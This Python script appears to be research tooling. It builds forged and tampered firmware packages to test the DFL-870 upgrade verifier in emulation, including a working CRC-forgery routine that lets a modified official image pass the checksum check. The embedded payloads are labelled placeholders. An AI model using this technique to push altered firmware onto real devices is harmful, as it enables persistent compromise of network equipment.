#!/usr/bin/env python3
"""Build the FPKG test packages used for the emulation of the DFL-870 upgrade verifier.

Layout (reverse engineered from fwcore.cfx VA 0x1075CBA0):
  12-byte header  : "FPKG" | 01 00 00 00 | header_len (BE32, counts header + TLVs)
  TLVs            : type (BE32) | length (BE32) | value      (types: 1 model, 2 package type, 3 attr, 4 platform, 6 version, 7 time)
  entries         : 3 pad bytes | 1c 01 | entry type (LE32: 0 data, 2 checksum, 3 signature) | length (BE24) | 16-byte name | data
The device CRC is CRC-32 (poly 0x04C11DB7, init 0, no reflection, no final xor) with the
table truncated to its low byte (fwcore 0x1028BA80 stores only AL), stored big-endian.
"""
import sys, os, struct, hashlib

def be32(v): return struct.pack(">I", v)
def tlv(t, v): return be32(t) + be32(len(v)) + v
def entry(etype, name, data):
    return b"\0\0\0\x1c\x01" + struct.pack("<I", etype) + len(data).to_bytes(3, "big") + name.encode().ljust(16, b"\0") + data

# device CRC table (low byte only)
_T = []
for i in range(256):
    c = i << 24
    for _ in range(8):
        c = ((c << 1) ^ 0x04C11DB7) & 0xffffffff if c & 0x80000000 else (c << 1) & 0xffffffff
    _T.append(c & 0xff)
def dev_crc(data, crc=0):
    for b in data:
        crc = ((crc << 8) & 0xffffffff) ^ _T[((crc >> 24) ^ b) & 0xff]
    return crc

# linear maps over GF(2) on 32-bit registers: A(c) = (c<<8) ^ T8[c>>24], B(b) = T8[b]
def apply(F, v):
    r = 0
    for i in range(32):
        if v >> i & 1: r ^= F[i]
    return r
def compose(F, G):           # F after G
    return [apply(F, G[i]) for i in range(32)]
A = [((1 << i) << 8) & 0xffffffff ^ _T[(1 << i) >> 24] for i in range(32)]
def Apow(n):
    R = [1 << i for i in range(32)]            # identity
    B = A
    while n:
        if n & 1: R = compose(B, R)
        B = compose(B, B)
        n >>= 1
    return R

def build(pkg_type, platform=2, with_sig=False, model=b"DFL-870"):
    tlvs = (tlv(1, model.ljust(24, b"\0")) + tlv(3, be32(2)) + tlv(2, be32(pkg_type)) +
            tlv(4, be32(platform)) + tlv(6, b"2.27.32") + tlv(7, be32(0x5d52cd9a)))
    head = b"FPKG" + b"\x01\x00\x00\x00" + be32(12 + len(tlvs)) + tlvs
    def fake_pe(tag, size):
        p = b"MZ" + b"\x90" * 62 + tag + b"\r\n"
        return p.ljust(size, b"\x41")
    body = b""
    body += entry(0, "fwcore.cfx", fake_pe(b"ATTACKER-CONTROLLED FIRMWARE CORE (unsigned, CRC-32 only)", 0x1000))
    body += entry(0, "fwloader.cfx", fake_pe(b"ATTACKER-CONTROLLED CORE LOADER", 0x400))
    body += entry(0, "bootmenu.cfx", fake_pe(b"ATTACKER-CONTROLLED BOOT MENU", 0x400))
    body += entry(2, "checksum", b"\0\0\0\0")
    data = head + body
    crc = dev_crc(data[:-4])
    data = data[:-4] + be32(crc)
    if with_sig:
        data += entry(3, "signature", bytes((i * 7 + 3) & 0xff for i in range(256)))   # garbage 256-byte "signature"
    return data

def main():
    src, outdir = sys.argv[1], sys.argv[2]
    os.makedirs(outdir, exist_ok=True)
    orig = open(src, "rb").read()

    # --- tampered official package: flip one byte of the fwcore.cfx payload, fix the CRC ---
    n = 0x127f439                      # bytes covered by the device CRC (everything before the checksum value)
    p = 0x4bb200                       # inside the bzip2-compressed fwcore.cfx payload
    d = 0xff                           # XOR mask applied to the byte
    old_crc = struct.unpack(">I", orig[n:n + 4])[0]
    delta = apply(Apow(n - 1 - p), _T[d])
    new_crc = old_crc ^ delta
    tam = bytearray(orig); tam[p] ^= 0xff
    tam[n:n + 4] = be32(new_crc)
    # cross-check with the slow reference implementation
    ref = dev_crc(bytes(tam[:n]))
    print("tampered: byte 0x%X %02x -> %02x, CRC 0x%08x -> 0x%08x (reference recompute 0x%08x, match=%s)" %
          (p, orig[p], tam[p], old_crc, new_crc, ref, ref == new_crc))
    open(os.path.join(outdir, "pkg_tampered_type3.img"), "wb").write(bytes(tam))

    # --- forged packages (no valid signature anywhere) ---
    for fn, kw in (("pkg_forged_type2.fpkg", dict(pkg_type=2)),
                   ("pkg_forged_type2_clavister_platform.fpkg", dict(pkg_type=2, platform=1)),
                   ("pkg_forged_type3_badsig.fpkg", dict(pkg_type=3, with_sig=True)),
                   ("pkg_forged_type7.fpkg", dict(pkg_type=7))):
        data = build(**kw)
        open(os.path.join(outdir, fn), "wb").write(data)
        print("%-44s %6d bytes  sha256=%s" % (fn, len(data), hashlib.sha256(data).hexdigest()[:16]))
    # structural sanity check of the forged type-2 package against the parser rules
    f2 = build(pkg_type=2)
    assert f2[:4] == b"FPKG" and struct.unpack(">I", f2[8:12])[0] == 107 and f2[0x6b:0x6e] == b"\0\0\0" and f2[0x6e:0x70] == b"\x1c\x01"
    print("forged type-2 package: header_len=%d, CRC over %d bytes = 0x%08x" %
          (struct.unpack(">I", f2[8:12])[0], len(f2) - 4, dev_crc(f2[:-4])))

main()
